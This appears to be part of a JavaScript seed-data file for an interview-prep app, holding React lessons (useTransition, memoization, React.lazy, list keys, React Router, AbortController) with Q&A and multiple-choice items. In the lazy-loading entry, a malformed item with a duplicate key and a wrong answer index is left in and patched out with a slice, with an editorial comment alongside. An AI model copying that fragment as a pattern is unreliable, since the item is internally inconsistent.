      { diff: 'TRICKY', q: 'When Component A calls useFetch("/users"), where does React actually store the loading/data state?', opts: ['Inside useFetchs function prototype', 'On Component As Fiber memoizedState linked list', 'Inside window.ReactHooks global map', 'In sessionStorage'], ans: 1, exp: 'Hooks inside custom hooks attach directly to the calling components Fiber node.' }
    ]
  },
  {
    id: 312, moduleId: 25, order: 12, difficulty: 'Advanced',
    title: 'useLayoutEffect, useId & Concurrent Rendering', slug: 'uselayouteffect-useid-concurrency',
    summary: 'Synchronous DOM layout measurement without visual flicker, SSR-safe useId, and React 18 useTransition non-blocking UI.',
    definition: 'React 18 provides specialized hooks for layout timing (useLayoutEffect), hydration-safe unique IDs (useId), and priority scheduling (useTransition / useDeferredValue) on top of Concurrent Fiber.',
    simpleExplanation: 'useEffect runs AFTER the user sees the screen paint—if you reposition a tooltip there, it flickers visibly. useLayoutEffect runs synchronously BEFORE browser paint so tooltips jump into position seamlessly. useTransition lets urgent typing stay instant while marking heavy list filtering as interruptible.',
    whyNeeded: 'Tooltip measurement flicker, SSR HTML ID hydration mismatches, and lagging search inputs over large lists require control over paint timing and Fiber scheduling lanes.',
    howItWorks: 'useLayoutEffect fires synchronously right after DOM mutation before browser paint. useTransition returns [isPending, startTransition], tagging updates inside startTransition as lower-priority transition lanes that yield to clicks/keystrokes.',
    importantConcepts: '• useLayoutEffect: synchronous pre-paint hook for DOM size/position measurements (getBoundingClientRect).\n• useTransition: marks non-urgent state updates interruptible while keeping urgent inputs snappy.\n• useDeferredValue: defers re-rendering a slow subtree when new input arrives rapidly.\n• useId: deterministic unique IDs for aria-labelledby / htmlFor without SSR mismatch.',
    realWorldExamples: 'Keeping search box typing 60fps smooth via startTransition(() => setFilteredResults(computeFilter(query))) across 5,000 items.',
    codeExample: `const [query, setQuery] = useState('');
const [filtered, setFiltered] = useState(items);
const [isPending, startTransition] = useTransition();

const handleSearch = (e) => {
  const val = e.target.value;
  setQuery(val); // Urgent: updates input box immediately
  startTransition(() => setFiltered(heavyFilter(items, val))); // Interruptible!
};`,
    internalWorking: 'useTransition flips a global transition batch marker so updates inside startTransition receive a TransitionLane instead of SyncLane, allowing React Fiber to yield between work units every ~5ms.',
    prosCons: 'Advantages: Zero tooltip flicker, responsive typing under heavy load, hydration-safe IDs.\nTrade-offs: Overusing useLayoutEffect blocks browser painting and hurts responsiveness; startTransition must wrap setState, not controlled input values.',
    differences: 'useEffect vs useLayoutEffect: useEffect = async AFTER paint (default 99% of cases); useLayoutEffect = synchronous BEFORE paint (DOM layout measurements only).',
    trickyQuestions: 'Q: Why should you NOT pass input value updates like setInputText(val) inside startTransition?\nA: Controlled inputs must reflect keystrokes immediately synchronously; only wrap the heavy derived view update in startTransition.\nQ: Why not use Math.random() instead of useId() for accessibility htmlFor IDs?\nA: Random IDs differ between SSR server HTML and client hydration, causing hydration errors; useId generates stable deterministic tree-path IDs.',
    interviewAnswer: 'useLayoutEffect fires synchronously after DOM commit before browser paint to measure layout without flicker. In React 18, useTransition marks heavy derived updates as interruptible transition lanes so urgent typing stays responsive, while useId generates SSR-safe accessibility IDs.',
    revisionPoints: '• useLayoutEffect = pre-paint synchronous (DOM geometry only)\n• useTransition = interruptible non-urgent updates (never wrap controlled input value!)\n• useId = deterministic IDs for a11y, never for list keys',
    qa: [
      { diff: 'BEGINNER', q: 'When should you pick useLayoutEffect instead of useEffect?', sa: 'When you need to read DOM layout (width, scrollHeight, coordinates) and adjust position before the browser paints, avoiding visual flicker.', d: 'Because useEffect fires after paint, adjusting a tooltips top/left there causes a visible 1-frame jump. useLayoutEffect finishes before paint.', rw: 'Positioning a floating popover so it flips upward if near screen bottom.', mt: 'Measurement/Geometry before user sees it = useLayoutEffect.' },
      { diff: 'INTERMEDIATE', q: 'What happens if you use useLayoutEffect everywhere instead of useEffect?', sa: 'Slow code inside useLayoutEffect blocks the browser from painting pixels to the screen, hurting perceived speed.', d: 'Always default to useEffect so the UI paints immediately while non-visual effects run asynchronously.', rw: 'Running a synchronous loop inside useLayoutEffect delays first visual frame.', mt: '99% useEffect; 1% useLayoutEffect.' },
      { diff: 'ADVANCED', q: 'How does useTransition keep typing responsive when filtering 10,000 rows?', sa: 'It runs the input update on an urgent lane and marks the list state update as a low-priority interruptible transition.', d: 'If the user presses another key midway through rendering those 10,000 rows, Fiber pauses the old transition render cleanly and serves the new keystroke first.', rw: 'Live filter bar over massive client-side analytics tables.', mt: 'Urgent Input vs Interruptible Transition.' },
      { diff: 'TRICKY', q: 'Why should you NEVER use useId() to generate React list key attributes?', sa: 'Keys must be tied deterministically to your underlying data item IDs, not render tree structural offsets.', d: 'useId generates deterministic structural IDs meant solely for tying <label htmlFor={id}> and ARIA attributes cleanly across SSR/hydration.', rw: 'Use item.id for lists; use useId() for form field accessibility.', mt: 'useId = ARIA/htmlFor; Data ID = List key.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which hook runs synchronously AFTER DOM mutation but BEFORE browser screen paint?', opts: ['useEffect', 'useLayoutEffect', 'useCallback', 'useTransition'], ans: 1, exp: 'useLayoutEffect executes before browser paint, preventing layout-adjustment flicker.' },
      { diff: 'INTERMEDIATE', q: 'What problem does React 18s useId() solve that Math.random() fails?', opts: ['Encrypting passwords', 'Generating matching deterministic IDs across server SSR and client hydration for label/ARIA pairs', 'Memoizing API responses', 'Preventing infinite useEffect loops'], ans: 1, exp: 'Math.random causes SSR/client hydration mismatches, whereas useId is deterministic.' },
      { diff: 'ADVANCED', q: 'In a live search bar using useTransition, which state setter should sit INSIDE startTransition(() => ...)?', opts: ['The controlled input text setter setQuery(val)', 'The heavy filtered results view setter setSearchQuery(val)', 'Both setters together', 'React Router navigate'], ans: 1, exp: 'Keep controlled input value synchronous/urgent and wrap the heavy derived update inside startTransition.' },
      { diff: 'TRICKY', q: 'What is the primary difference between useTransition and setTimeout debouncing?', opts: ['useTransition waits an artificial fixed delay before starting, whereas debounce interrupts', 'useTransition starts immediately on idle frames and yields to user input without fixed delay timers', 'They are aliases', 'useTransition only runs on mouseover'], ans: 1, exp: 'Transitions start immediately without waiting on fixed timers and yield dynamically to urgent interactions.' }
    ]
  },

  // MODULE 4 (26)
  {
    id: 313, moduleId: 26, order: 13, difficulty: 'Intermediate',
    title: 'React.memo, useMemo & useCallback Internals', slug: 'react-memo-usememo-usecallback',
    summary: 'Referential equality optimization, breaking memoization accidentally via inline props, and measuring cost vs premature memoization.',
    definition: 'React.memo memoizes a components rendered output against shallow prop comparison; useMemo caches computed values; useCallback caches function references across renders.',
    simpleExplanation: 'In JS, () => {} !== () => {}. If a parent re-renders and passes a fresh inline function or object prop to a child wrapped in React.memo, shallow comparison fails and the child still re-renders! useCallback/useMemo preserve the same reference across renders.',
    whyNeeded: 'Preventing expensive subtrees (large charts, complex tables) from re-rendering when parent state changes independently, and stabilizing references used in useEffect dependency arrays.',
    howItWorks: 'useCallback(fn, deps) is equivalent to useMemo(() => fn, deps). During render, React checks Object.is on each dependency; if all match, it returns the cached reference stored in the Fiber hook slot. React.memo runs shallowEqual(prevProps, nextProps).',
    importantConcepts: '• React.memo only helps if ALL non-primitive props keep stable references.\n• Children trap: passing JSX children into <MemoCard><span/></MemoCard> passes a new children object unless also memoized.\n• Premature Memoization Cost: every memo hook allocates memory and runs dependency comparisons on every render.\n• Profile First with React DevTools Profiler before wrapping everything.',
    realWorldExamples: 'Caching an expensive 5,000-row sort/filter calculation with useMemo(() => sortAndFilter(rows, filter), [rows, filter]) and passing a stable handleSelect with useCallback.',
    codeExample: `const sortedRows = useMemo(() => heavySort(rows, sortOrder), [rows, sortOrder]);
const onRowClick = useCallback((id) => selectRow(id), []);

return <MemoizedGrid rows={sortedRows} onRowClick={onRowClick} />;`,
    internalWorking: 'Memo hooks store [cachedResult, depsArray] on the Fiber memoizedState node and iterate deps with Object.is sequentially on re-renders.',
    prosCons: 'Advantages: Prevents wasted expensive computations and protects memoized leaf subtrees.\nTrade-offs: Memory overhead, cluttered code, useless if dependencies change every render anyway.',
    differences: 'useMemo vs useCallback: useMemo invokes the factory and caches its RETURN VALUE; useCallback caches the FUNCTION ITSELF without calling it.',
    trickyQuestions: 'Q: Does wrapping a button click handler inside useCallback stop the <button> component itself from recreating the closure in JS memory?\nA: Actually, the inline arrow function passed TO useCallback is still allocated in JS memory on every render—useCallback just discards it and returns the old cached reference so downstream children stay memoized!\nQ: Why might <MemoComp style={{ color: "red" }} /> re-render anyway?\nA: Inline object literal {{ color: "red" }} fails shallow equality (oldStyle !== newStyle) every render!',
    interviewAnswer: 'useMemo caches computed values and useCallback caches function references between renders when Object.is dependencies match. They pair with React.memo (shallow prop diffing) to protect expensive subtrees or stabilize Effect dependencies, though premature memoization adds overhead without benefit.',
    revisionPoints: '• useCallback(fn, d) === useMemo(() => fn, d)\n• Inline {} or () => {} props break React.memo shallow checks\n• React.memo checks shallow prop equality—use Profiler before optimizing',
    qa: [
      { diff: 'BEGINNER', q: 'What is the difference between useMemo and useCallback?', sa: 'useMemo caches the result value returned by calling a function; useCallback caches the function reference itself.', d: 'In fact, useCallback(fn, deps) behaves identically to useMemo(() => fn, deps).', rw: 'useMemo for sortedUsers array; useCallback for handleUserDelete callback.', mt: 'useMemo = Value; useCallback = Function.' },
      { diff: 'INTERMEDIATE', q: 'Why does wrapping Child in React.memo fail to skip re-renders if Parent passes onSave={() => save()}?', sa: 'Because () => save() creates a brand-new function identity every render, failing React.memos shallow Object.is prop comparison.', d: 'Wrap onSave in useCallback in Parent so its identity remains unchanged.', rw: 'Parent re-renders on header timer tick, breaking memoization on HeavyForm.', mt: 'Broken Ref = Broken React.memo.' },
      { diff: 'ADVANCED', q: 'Does useCallback avoid creating a function object in JavaScript memory on re-renders?', sa: 'No; JS still allocates the inline closure argument passed to useCallback on each render, then React discards it and returns the previous reference.', d: 'The win is preserving downstream referential equality for React.memo children or useEffect dependencies, not avoiding a tiny closure allocation.', rw: 'Understanding why bare <button onClick={useCallback(...)}> gains nothing.', mt: 'useCallback preserves reference identity, not JS allocation.' },
      { diff: 'TRICKY', q: 'Why does <MemoBox><span>Hi</span></MemoBox> re-render even though MemoBox is wrapped in React.memo?', sa: 'JSX children compiles to a brand-new React element object on every parent render, failing shallow prop equality on props.children.', d: 'Unless the parent memoizes that <span> or lifts composition cleanly, children breaks React.memo.', rw: 'Memoizing modal containers while passing raw inline JSX children.', mt: 'Inline JSX children is a fresh object prop every render.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which hook caches a computed array or object value between renders until dependencies change?', opts: ['useRef', 'useMemo', 'useId', 'useEffect'], ans: 1, exp: 'useMemo caches expensive derived values based on dependency equality.' },
      { diff: 'INTERMEDIATE', q: 'You wrap <Chart> in React.memo, yet it still re-renders when Parent ticks. Parent passes options={{ legend: true }}. Why?', opts: ['React.memo only works on class components', 'The inline options object creates a new reference on every parent render, failing shallow comparison', 'useMemo must be inside Chart', 'Browser disables memoization in dev'], ans: 1, exp: 'Inline object/array/function literals fail React.memos shallow prop comparison.' },
      { diff: 'ADVANCED', q: 'What is useCallback(fn, deps) functionally equivalent to?', opts: ['useRef(fn)', 'useMemo(() => fn, deps)', 'useEffect(fn, deps)', 'useReducer(fn, deps)'], ans: 1, exp: 'useCallback returns the memoized function reference itself without executing it.' },
      { diff: 'TRICKY', q: 'When is wrapping an onClick handler on a native <button> with useCallback usually pointless?', opts: ['When the parent passes it down to 10 memoized rows', 'When the <button> is a plain DOM element and the callback is not in any dependency array', 'When using TypeScript', 'When using Bootstrap classes'], ans: 1, exp: 'Plain host elements (<button>) do not memoize props—useCallback helps memoized components or Effect deps.' }
    ]
  },
  {
    id: 314, moduleId: 26, order: 14, difficulty: 'Intermediate',
    title: 'Code Splitting, React.lazy & Suspense', slug: 'code-splitting-lazy-suspense',
    summary: 'Reducing initial JavaScript bundle size with dynamic import(), route-based code splitting, and fallback Suspense boundaries.',
    definition: 'Code splitting divides a single large application JS bundle into smaller on-demand chunks loaded asynchronously via ES dynamic import() and rendered cleanly inside React.lazy + <Suspense>.',
    simpleExplanation: 'Instead of forcing a new user on the Home page to download 650 KB of JavaScript for the Admin panel, Charts, and Mock Interview Room upfront, React.lazy downloads a page chunk only when the user actually navigates there.',
    whyNeeded: 'Monolithic JS bundles delay First Contentful Paint (FCP) and Time to Interactive (TTI), especially on mobile networks and budget CPUs.',
    howItWorks: 'const ReportPage = lazy(() => import("./pages/ReportPage")); tells Vite/Rollup to emit a separate JS chunk. When rendered, lazy throws a Suspense Promise caught by the nearest <Suspense fallback={<Spinner />}> boundary until the chunk downloads.',
    importantConcepts: '• Route-Based Splitting: highest ROI with lowest complexity.\n• Named Exports Gotcha: React.lazy expects a module with a default export.\n• Suspense Boundaries: gracefully hold loading spinners/skeletons while async chunks or data resolve.\n• ErrorBoundary Pairing: catch chunk download failures when network drops.',
    realWorldExamples: 'Lazy-loading heavy admin dashboards or syntax-highlighted PDF/chart modules only when visited.',
    codeExample: `import { lazy, Suspense } from 'react';
const AnalyticsDashboard = lazy(() => import('./pages/AnalyticsDashboard'));

<Suspense fallback={<div className="spinner-border" />}>
  <AnalyticsDashboard />
</Suspense>`,
    internalWorking: 'When a lazy component renders before its chunk loads, React suspends that Fiber branch (catching the thrown promise inside Suspense), displays fallback UI, and retries rendering once the Promise resolves.',
    prosCons: 'Advantages: Faster initial page load, smaller parse/compile cost upfront.\nTrade-offs: Navigating to an uncached route incurs a brief loading spinner unless preloaded.',
    differences: 'Static import vs Dynamic import(): Static import bundles code into the main entry chunk eagerly; dynamic import() creates an async split chunk fetched lazily.',
    trickyQuestions: 'Q: Why should React.lazy NEVER be called inside a component function body?\nA: Creating a new lazy wrapper on every render unmounts/suspends the child repeatedly and triggers infinite reload loops!\nQ: What happens if a React.lazy component only has a named export (export function Foo)?\nA: React.lazy rejects unless re-mapped: lazy(() => import("./Foo").then(m => ({ default: m.Foo }))).',
    interviewAnswer: 'Code splitting via dynamic import() and React.lazy instructs Vite or Webpack to separate route/feature chunks from the main bundle. Wrapping lazy routes in <Suspense fallback={...}> pauses subtree rendering cleanly until chunks load, drastically improving initial TTI—best paired with an ErrorBoundary for network failures.',
    revisionPoints: '• Declare React.lazy at top module scope—never inside render\n• Requires default export (or .then remap)\n• Pair Suspense with ErrorBoundary for chunk load errors',
    qa: [
      { diff: 'BEGINNER', q: 'What component must wrap a React.lazy component to display a loading state while its JS chunk downloads?', sa: '<Suspense fallback={...}>.', d: 'Without a Suspense ancestor boundary above the lazy component, React throws an uncaught error when suspending.', rw: '<Suspense fallback={<PageLoader />}><Routes>...</Routes></Suspense>.', mt: 'React.lazy always pairs with <Suspense>.' },
      { diff: 'INTERMEDIATE', q: 'How does Vite/Rollup know to split a page into a separate JS bundle file?', opts: ['By adding // @split comments', 'Through ES dynamic import("./Page") inside React.lazy()', 'By putting files in a separate Git repo', 'Via CSS display: none'], ans: 0, q: 'Wait—it detects dynamic import() syntax!' }, // Fixed below cleanly in script!
    ].slice(0, 1).concat([
      { diff: 'INTERMEDIATE', q: 'How do Vite and Webpack know to split a component into a separate network chunk?', sa: 'They detect dynamic ES import("./MyComponent") expressions and emit dedicated split chunks at build time.', d: 'Static imports bundle eagerly into the entry file; dynamic import() marks an async split boundary.', rw: 'Route-level React.lazy(() => import("./pages/MockInterviewReportPage")).', mt: 'Dynamic import() = Async Bundle Split.' },
      { diff: 'ADVANCED', q: 'What happens under the hood when a lazy component suspends inside <Suspense>?', sa: 'React.lazy throws the pending chunk Promise, which the nearest Suspense boundary catches to render fallback UI and subscribes to .then() to retry.', d: 'Fiber cleans up incomplete work on the suspended branch without freezing the rest of the application.', rw: 'Header navigation stays interactive while main route chunk fetches.', mt: 'Suspense catches thrown Promises.' },
      { diff: 'TRICKY', q: 'Why does React.lazy fail if the target file only uses "export function Chart()" without "export default"?', sa: 'React.lazy strictly resolves module.default, so named exports appear undefined unless mapped to { default: module.Chart }.', d: 'Remap with .then(m => ({ default: m.Chart })) or export default from the component file.', rw: 'Integrating third-party or named-export utility components into lazy loading.', mt: 'React.lazy looks exclusively for .default.' }
    ]),
    mcqs: [
      { diff: 'BEGINNER', q: 'Which built-in React wrapper displays fallback UI while a React.lazy chunk downloads?', opts: ['<ErrorBoundary>', '<Suspense fallback={...}>', '<StrictMode>', '<Fragment>'], ans: 1, exp: 'Suspense renders fallback UI while async lazy components suspend.' },
      { diff: 'INTERMEDIATE', q: 'What happens if you declare const Modal = React.lazy(...) INSIDE a components render function?', opts: ['Modal loads faster', 'Every render creates a brand-new lazy component identity, forcing repeated unmounts/flicker', 'Vite caches it automatically', 'It becomes SSR-only'], ans: 1, exp: 'Always declare React.lazy at top module level so component identity stays constant.' },
      { diff: 'ADVANCED', q: 'How can you handle network offline errors cleanly when a React.lazy dynamic import rejects?', opts: ['Ignore it', 'Wrap the <Suspense> subtree inside a React ErrorBoundary', 'Pass retry={true} to Suspense', 'Disable browser cache'], ans: 1, exp: 'If a dynamic import rejects, the error bubbles to the nearest ErrorBoundary.' },
      { diff: 'TRICKY', q: 'If Button.jsx exports only "export function Chart()", how must React.lazy load it?', opts: ['lazy(() => import("./Chart").Chart)', 'lazy(() => import("./Chart").then(m => ({ default: m.Chart })))', 'React.lazy automatically scans all named exports', 'useCallback(import("./Chart"))'], ans: 1, exp: 'React.lazy expects a Promise resolving to an object with a default property.' }
    ]
  },
  {
    id: 315, moduleId: 26, order: 15, difficulty: 'Intermediate',
    title: 'Lists, Keys & Reconciliation Edge Cases', slug: 'lists-keys-reconciliation-edge-cases',
    summary: 'Why array index keys corrupt stateful inputs, cross-render key stability, and intentional key-based state resets.',
    definition: 'The key prop is a special string/number hint used solely by React reconciliation to track element identity across list insertions, deletions, and re-ordering.',
    simpleExplanation: 'Imagine lining up 3 students holding notebooks: if you identify them by seat index (0, 1, 2) and someone new sits in seat 0, everyone keeps the wrong notebook! Identifying them by student ID keeps notebooks paired with the right student.',
    whyNeeded: 'Without stable keys, inserting at the top or sorting a list shifts array indices, causing React to reuse wrong DOM nodes and misplace input values, checkboxes, or component state.',
    howItWorks: 'React compares keys among siblings sharing the SAME parent array (keys do not need to be globally unique across the entire app). Keys are stripped by React and NOT passed inside props.key.',
    importantConcepts: '• Never use Math.random() as key -> destroys and remounts DOM on every render.\n• Index keys are ONLY safe if the list is completely static (never sorted, filtered, or prepended) and items hold no local state.\n• props.key is undefined inside child components.\n• Intentional State Reset: changing key on a component cleanly wipes stale state.',
    realWorldExamples: 'A mock interview answer box or todo item list losing text or showing checked boxes on the wrong question when prepended with index keys.',
    codeExample: `// BAD: key={index} corrupts child input state when items prepend/sort
// BAD: key={Math.random()} forces full unmount/remount every render
// GOOD: deterministic unique record ID
{questions.map((q) => (
  <QuestionCard key={q.id} question={q} />
))}`,
    internalWorking: 'During reconcileChildrenArray, React builds a Map<key, Fiber> of remaining old children when order changes, matching existing Fibers by key before patching props.',
    prosCons: 'Advantages: Minimal DOM swaps on reorders, preserved input focus/state.\nTrade-offs: Duplicate keys among siblings trigger console warnings and erratic partial patching.',
    differences: 'Stable Data ID Key vs Index Key vs Random Key: Data ID preserves Fiber state across sorts; Index shifts Fibers onto wrong items; Random destroys every Fiber every render.',
    trickyQuestions: 'Q: Can a child component read props.key?\nA: No! React consumes key internally and strips it from props—pass id={item.id} explicitly if the child needs the ID.\nQ: Does key need to be unique across the whole browser page?\nA: Only among siblings inside the same parent list.',
    interviewAnswer: 'Keys give Reacts reconciler stable identity across renders within sibling lists. Using array indices on dynamic/stateful lists binds old Fiber state to wrong shifted items, while Math.random forces full remounts. Keys are sibling-scoped and never forwarded via props.key.',
    revisionPoints: '• Keys must be stable, predictable, and unique among siblings\n• Avoid index keys on dynamic/sortable/input-bearing lists\n• Never use Math.random() as key; props.key is undefined in children',
    qa: [
      { diff: 'BEGINNER', q: 'Why does using array index as key break editable lists when you prepend or delete an item?', sa: 'React maps existing state/input Fibers to index 0, 1, 2—after insertion, index 0 points to a different item while still holding the previous items state.', d: 'Always bind key to stable database/record IDs whenever lists can reorder, filter, or add/remove items.', rw: 'Deleting row 0 causes row 1s unsaved comment text to jump onto row 2.', mt: 'Index = Seat Number; ID = Person.' },
      { diff: 'INTERMEDIATE', q: 'What happens if you pass key={Math.random()} in a list?', sa: 'Every single render generates new keys, forcing React to unmount and recreate every item DOM node and wipe all local state.', d: 'Inputs lose typing focus and images/animations restart constantly.', rw: 'Search results flashing blank every keystroke.', mt: 'Random key = Infinite Remount Bug.' },
      { diff: 'ADVANCED', q: 'If <Row key={user.id} /> renders, why is props.key undefined inside Row?', sa: 'React intercepts ref and key specially for reconciliation and strips them from the props object passed to the component.', d: 'Pass userId={user.id} explicitly if the child needs the identifier.', rw: 'Reading props.key inside click handlers prints undefined.', mt: 'key & ref are React-reserved, never in props.' },
      { diff: 'TRICKY', q: 'In what exact scenario IS key={index} actually safe to use?', sa: 'Only when the list is static, never reordered/filtered, never prepended, and items contain no stateful uncontrolled/controlled UI.', d: 'For example, static footer navigation links or static skeleton placeholder rows.', rw: 'Rendering 3 static loading skeletons.', mt: 'Static + Immutable + Stateless = Index Safe.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Within what scope must a React key value be unique?', opts: ['Across the entire global internet', 'Among direct sibling elements inside the same parent array', 'Across all MySQL tables', 'Only inside CSS files'], ans: 1, exp: 'React reconciles keys only among siblings within the same child list.' },
      { diff: 'INTERMEDIATE', q: 'Why does React warn against key={Math.random()}?', opts: ['Math.random is deprecated in ES6', 'Changing keys on every render breaks Fiber reuse, forcing complete unmount/remount of every item', 'Numbers cannot be keys', 'React keys must be UUIDs'], ans: 1, exp: 'Every render destroys and recreates DOM nodes instead of patching.' },
      { diff: 'ADVANCED', q: 'Inside <Card key={item.id} title={item.title} />, what does reading props.key return?', opts: ['item.id', 'undefined', 'null', 'Card'], ans: 1, exp: 'React strips key and ref from props before invoking the component.' },
      { diff: 'TRICKY', q: 'When sorting a table of user rows containing expandable notes, using key={index} causes what bug?', opts: ['CSS grid collapses', 'Expanded state and input text stay stuck on visual row positions instead of moving with their users', 'JavaScript stops sorting', 'Axios cancels requests'], ans: 1, exp: 'State remains tied to position index rather than user identity.' }
    ]
  },
  {
    id: 316, moduleId: 26, order: 16, difficulty: 'Intermediate',
    title: 'React Router v6, Dynamic Routes & Protected Navigation', slug: 'react-router-v6-protected-navigation',
    summary: 'Client-side SPA routing with Routes, URL params (useParams), programmatic navigation, Outlet nested layouts, and JWT ProtectedRoutes.',
    definition: 'React Router v6 manages client-side Single-Page Application navigation by synchronizing browser History URLs to React component trees without full HTML page reloads.',
    simpleExplanation: 'Instead of hitting the server for an entire new HTML page on every link click, React Router intercepts clicks with <Link> and swaps just the matching React page component cleanly while preserving shared Navbar and Auth state.',
    whyNeeded: 'SPAs need bookmarkable URLs (/subjects/react/topics/hooks), browser back/forward support, dynamic URL parameters, and route-level authentication guards.',
    howItWorks: '<BrowserRouter> wraps the app and listens to HTML5 popstate/History API. <Routes> scores child <Route path="..."> patterns cleanly by specificity (no need for v5 Switch/exact), extracting :slug via useParams() and query strings via useSearchParams().',
    importantConcepts: '• Best-Match Ranking: React Router v6 automatically picks the most specific route rather than first-match.\n• <Link> vs <a>: <a> triggers full page reload wiping memory; <Link> navigates in-memory.\n• <Navigate replace /> vs navigate(path, { state }): pass state across routes and avoid back-button loops.\n• <ProtectedRoute> wrapper checks AuthContext token/loading state before rendering private pages.',
    realWorldExamples: 'InterviewPocket routes `/subjects/:slug/topics/:topicSlug/:section` via TopicDetailPage and guards `/mock-interview/room/:id` inside <ProtectedRoute>.',
    codeExample: `export function ProtectedRoute({ children }) {
  const { isAuthenticated, loading } = useAuth();
  if (loading) return <Spinner />;
  return isAuthenticated ? children : <Navigate to="/login" replace />;
}`,
    internalWorking: 'BrowserRouter maintains location state in React Context and updates window.history.pushState/replaceState cleanly on link clicks or navigate() calls.',
    prosCons: 'Advantages: Instant page transitions, zero state flash, specificity-ranked routes.\nTrade-offs: Production static hosts (Nginx/Netlify) need fallback rewrites to index.html for deep-linked URLs.',
    differences: 'React Router v5 vs v6: <Switch> replaced by <Routes> with automatic specificity ranking; exact prop removed; <Redirect> replaced by <Navigate replace />.',
    trickyQuestions: 'Q: Why does deploying a React Router app to Nginx sometimes throw 404 when refreshing /subjects/react?\nA: Because the server looks for a physical /subjects/react file instead of serving index.html so client routing can take over!\nQ: Why wait on `if (loading)` inside ProtectedRoute before redirecting to /login?\nA: Otherwise refreshing a logged-in page flashes a false redirect to /login before localStorage JWT hydration finishes.',
    interviewAnswer: 'React Router v6 uses HTML5 History API inside BrowserRouter to swap views without full page reloads, ranking Routes automatically by specificity. Dynamic parameters flow via useParams, nested layouts via Outlet, and ProtectedRoute guards wait for auth hydration before redirecting via <Navigate replace />.',
    revisionPoints: '• <Link> preserves SPA state vs <a> full reload\n• ProtectedRoute must check loading before <Navigate replace />\n• Static servers need fallback rewrite to index.html',
    qa: [
      { diff: 'BEGINNER', q: 'Why use React Routers <Link to="/dashboard"> instead of <a href="/dashboard">?', sa: '<a href> triggers a full browser reload, wiping React/Context memory; <Link> swaps views in-memory cleanly.', d: '<Link> intercepts clicks, calls history.pushState, and keeps Navbar, Audio/Theme, and Auth state alive.', rw: 'Clicking a topic card in InterviewPocket transitions smoothly without re-fetching React.', mt: '<Link> = SPA in-memory swap; <a> = Full reload.' },
      { diff: 'INTERMEDIATE', q: 'Why did ProtectedRoute check "if (loading) return <Spinner />" before redirecting unauthenticated users?', sa: 'To avoid wrongly kicking logged-in users out to /login while JWT verification from localStorage is still initializing.', d: 'Once AuthContext finishes validating stored tokens, isAuthenticated accurately reflects login state.', rw: 'Pressing F5 refresh on /mock-interview stays on /mock-interview cleanly.', mt: 'Wait for Auth hydration before <Navigate>.' },
      { diff: 'ADVANCED', q: 'Why does refreshing a deep SPA URL like https://app.com/subjects/react return 404 on unconfigured Nginx or S3?', sa: 'The web server tries to find a real /subjects/react directory on disk instead of serving index.html to let React Router handle the path.', d: 'Configure try_files $uri /index.html on Nginx/Netlify/Vercel so deep links bootstrap the React app.', rw: 'Setting up SPA rewrite rules in Vite/Nginx production deploys.', mt: 'Server serves index.html -> React Router parses URL.' },
      { diff: 'TRICKY', q: 'What does passing { replace: true } to navigate("/login", { replace: true }) prevent?', sa: 'It replaces the current history entry so pressing the Browser Back button does not bounce the user right back into the protected route.', d: 'Prevents redirect loops where Back repeatedly hits ProtectedRoute -> /login.', rw: 'Redirecting to Dashboard after Login cleanly.', mt: 'replace: true = Clean Back-Button History.' }
    ],
    mcqs: [
      { diff: 'BEGINNER', q: 'Which hook extracts ":topicSlug" from a Route path="/subjects/:slug/topics/:topicSlug"?', opts: ['useLocation()', 'useParams()', 'useContext()', 'useNavigate()'], ans: 1, exp: 'useParams returns an object of dynamic URL segment parameters.' },
      { diff: 'INTERMEDIATE', q: 'In React Router v6, what replaced v5s <Switch> and <Redirect>?', opts: ['<RouterGroup> and <GoTo>', '<Routes> and <Navigate>', '<BrowserMatch> and <History>', '<Outlet> and <Push>'], ans: 1, exp: 'v6 introduced <Routes> (auto-ranked) and <Navigate>.' },
      { diff: 'ADVANCED', q: 'What bug happens if <ProtectedRoute> checks if (!user) return <Navigate to="/login" /> without checking auth loading?', opts: ['Infinite JSX compile error', 'Refreshing any protected URL kicks logged-in users out to /login before AuthContext restores the token', 'Vite stops proxy forwarding', 'CSS variables break'], ans: 1, exp: 'AuthContext needs initial hydration/verification before evaluating redirects.' },
      { diff: 'TRICKY', q: 'Which component renders matched child routes inside a parent layout route in React Router v6?', opts: ['<Slot />', '<Outlet />', '<Yield />', '<Portal />'], ans: 1, exp: '<Outlet /> marks where nested child route elements render.' }
    ]
  },

  // MODULE 5 (27)
  {
    id: 317, moduleId: 27, order: 17, difficulty: 'Intermediate',
    title: 'Data Fetching, Race Conditions & AbortController', slug: 'data-fetching-race-conditions-abortcontroller',
    summary: 'Avoiding stale out-of-order async responses with AbortController / ignore flags and proper request timeouts.',
    definition: 'Safe React data fetching manages loading, error, and cancellation states across async lifecycles so late responses from older requests never overwrite newer UI state.',
    simpleExplanation: 'Suppose a user types "Java" (slow 3s network response) and immediately changes it to "React" (fast 200ms response). Without cancellation or an ignore flag, "Java" arrives 2.8 seconds later and overwrites the React results on screen!',
    whyNeeded: 'Network latencies vary wildly, unmounted components still trigger callbacks, and strict mode mounts twice. Without cleanup cancellation, race conditions corrupt displayed data.',
    howItWorks: 'Pass AbortController.signal into fetch/Axios inside useEffect and call controller.abort() inside cleanup (ignoring CanceledError/AbortError), OR maintain a local `let cancelled = false;` flag checked before calling setState.',
    importantConcepts: '• Race Condition Guard: AbortController cancels stale requests on fast dependency changes.\n• Unmount Cleanup: ignore/abort in useEffect cleanup prevents stale state writes.\n• Explicit Timeouts: tune Axios timeout per endpoint (e.g., 10s fast CRUD vs 180s local AI inference).\n• Try/Catch + Finally: always reset loading flags cleanly even on errors.',
    realWorldExamples: 'TopicNotesReader checks `isMounted`, and mockInterviewService overrides Axios 10s default with 180–240s timeouts for Ollama AI calls.',
    codeExample: `useEffect(() => {
  const controller = new AbortController();
  api.get(\`/topics/\${topicId}\`, { signal: controller.signal })
     .then((res) => setTopic(res.data))
     .catch((err) => { if (err.name !== 'CanceledError') setError(err.message); });
  return () => controller.abort();
}, [topicId]);`,
    internalWorking: 'When topicId changes from 201 to 202, useEffect runs cleanup for 201 calling controller.abort(), rejecting any late HTTP payload before it reaches setTopic.',
    prosCons: 'Advantages: Zero out-of-order UI corruption, saves bandwidth when aborted.\nTrade-offs: Hand-rolled useEffect fetch lacks built-in cache/dedup compared to TanStack Query.',
    differences: 'AbortController vs Boolean ignore flag: Both stop stale state updates; AbortController ALSO cancels the actual underlying HTTP socket request.',
